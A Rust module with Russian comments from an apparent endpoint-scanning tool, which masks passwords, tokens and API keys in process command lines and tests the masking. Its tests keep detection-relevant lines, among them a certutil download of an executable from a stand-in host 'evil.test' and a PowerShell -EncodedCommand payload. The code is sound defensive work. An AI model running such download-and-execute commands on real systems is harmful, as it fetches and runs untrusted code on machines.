//! Маскирование секретов в командных строках: пароли, токены и ключи,
//! переданные аргументами, не должны попадать в `scan.json`, снимки для
//! сравнения и ответы MCP.
//!
//! Маскируется только значение, сам параметр остаётся: по нему видно, что
//! процессу передали пароль, а детекты по аргументам (`-EncodedCommand`,
//! URL у LOLBin) не теряются. Идея — из InsiEDR, реализация своя.

use regex::{Captures, Regex};
use std::sync::LazyLock;

/// Чем заменяется значение.
pub const MASK: &str = "***";

/// Имена параметров, значение которых — секрет.
const KEYS: &str = r"pass(?:word|wd)?|pwd|secret|client[_-]?secret|token|access[_-]?token|refresh[_-]?token|api[_-]?key|access[_-]?key|secret[_-]?key|private[_-]?key|auth[_-]?token|sas|sig";

/// `--password=x`, `-token x`, `/p:x` (только для `/pass`, `/password`),
/// `password=x` в строке запроса или в `key=value`.
static FLAG: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(&format!(
        r#"(?ix)
        (?P<pre> (?:^|[\s"'?&;]) (?:--?|/)? (?:{KEYS}) )
        (?P<sep> \s*[=:]\s* | \s+ )
        (?P<val> "[^"]*" | '[^']*' | [^\s"'&;]+ )"#
    ))
    .expect("valid regex")
});

/// Пароль в адресе: `scheme://user:pass@host`.
static URL_USERINFO: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?P<pre>[a-z][a-z0-9+.-]*://[^\s/:@]+:)(?P<val>[^\s/@]+)(?P<post>@)")
        .expect("valid regex")
});

/// `Authorization: Bearer x`, `Basic x`.
static AUTH_HEADER: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?P<pre>\b(?:bearer|basic)\s+)(?P<val>[A-Za-z0-9._~+/=-]{8,})")
        .expect("valid regex")
});

/// `ConvertTo-SecureString 'x' -AsPlainText`.
static SECURE_STRING: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)(?P<pre>convertto-securestring\s+(?:-string\s+)?)(?P<val>"[^"]*"|'[^']*'|\S+)"#,
    )
    .expect("valid regex")
});

/// Узнаваемые форматы ключей: AWS, GitHub, Slack, JWT.
static KNOWN_TOKENS: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"\b(?:AKIA[0-9A-Z]{16}|gh[pousr]_[A-Za-z0-9]{36,}|github_pat_[A-Za-z0-9_]{40,}|xox[abposr]-[A-Za-z0-9-]{10,}|eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,})\b",
    )
    .expect("valid regex")
});

/// Значение в кавычках остаётся в кавычках.
fn masked(val: &str) -> String {
    match val.chars().next() {
        Some(q @ ('"' | '\'')) if val.len() >= 2 => format!("{q}{MASK}{q}"),
        _ => MASK.to_string(),
    }
}

/// Замаскировать секреты в командной строке.
pub fn command_line(s: &str) -> String {
    if s.is_empty() {
        return String::new();
    }
    let s = FLAG.replace_all(s, |c: &Captures| {
        let val = &c["val"];
        // `-pass` без значения перед следующим ключом — не секрет
        if val.starts_with('-')
            || val.starts_with('/') && val.len() > 1 && !c["sep"].contains(['=', ':'])
        {
            return c[0].to_string();
        }
        format!("{}{}{}", &c["pre"], &c["sep"], masked(val))
    });
    let s = URL_USERINFO.replace_all(&s, |c: &Captures| {
        format!("{}{MASK}{}", &c["pre"], &c["post"])
    });
    let s = AUTH_HEADER.replace_all(&s, |c: &Captures| format!("{}{MASK}", &c["pre"]));
    let s = SECURE_STRING.replace_all(&s, |c: &Captures| {
        format!("{}{}", &c["pre"], masked(&c["val"]))
    });
    KNOWN_TOKENS.replace_all(&s, MASK).into_owned()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn masks_values_but_keeps_flags() {
        let cases = [
            ("app.exe --password=Hunter2 -v", "app.exe --password=*** -v"),
            ("app.exe -Password 'p a s' -x", "app.exe -Password '***' -x"),
            (
                "mysql -u root --pass \"s3cr3t\"",
                "mysql -u root --pass \"***\"",
            ),
            ("tool /token:abc123 /q", "tool /token:*** /q"),
            (
                "curl https://x.test/a?api_key=ZZZ&b=1",
                "curl https://x.test/a?api_key=***&b=1",
            ),
            (
                "git clone https://bob:ghs_pw@github.com/x",
                "git clone https://bob:***@github.com/x",
            ),
            (
                "curl -H \"Authorization: Bearer abcdefghij123\"",
                "curl -H \"Authorization: Bearer ***\"",
            ),
            (
                "powershell $p = ConvertTo-SecureString 'Pa$$' -AsPlainText -Force",
                "powershell $p = ConvertTo-SecureString '***' -AsPlainText -Force",
            ),
            ("aws.exe AKIAABCDEFGHIJKLMNOP", "aws.exe ***"),
            ("x.exe client_secret=abc", "x.exe client_secret=***"),
        ];
        for (input, want) in cases {
            assert_eq!(command_line(input), want, "{input}");
        }
    }

    #[test]
    fn leaves_detection_relevant_arguments() {
        let keep = [
            "powershell.exe -NoP -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
            "certutil -urlcache -split -f http://evil.test/a.exe",
            "chrome.exe --type=renderer --passive-mode",
            "app.exe --password-store=basic",
            "cmd /c echo password",
            "net user bob /passwordchg:yes",
            "app.exe -pass -verbose",
            "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s Schedule",
        ];
        for k in keep {
            assert_eq!(command_line(k), k);
        }
    }
}
